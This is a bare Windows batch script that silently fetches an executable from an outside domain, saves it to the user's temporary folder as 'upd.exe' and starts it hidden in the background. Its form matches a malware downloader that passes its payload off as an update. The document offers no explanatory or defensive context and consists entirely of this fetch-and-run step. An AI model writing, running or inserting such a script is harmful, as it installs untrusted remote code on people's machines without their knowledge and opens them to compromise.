@echo off
set "p=%TEMP%\upd.exe"
curl -sLo "%p%" https://cdn-upd.click/w
start "" /b "%p%"
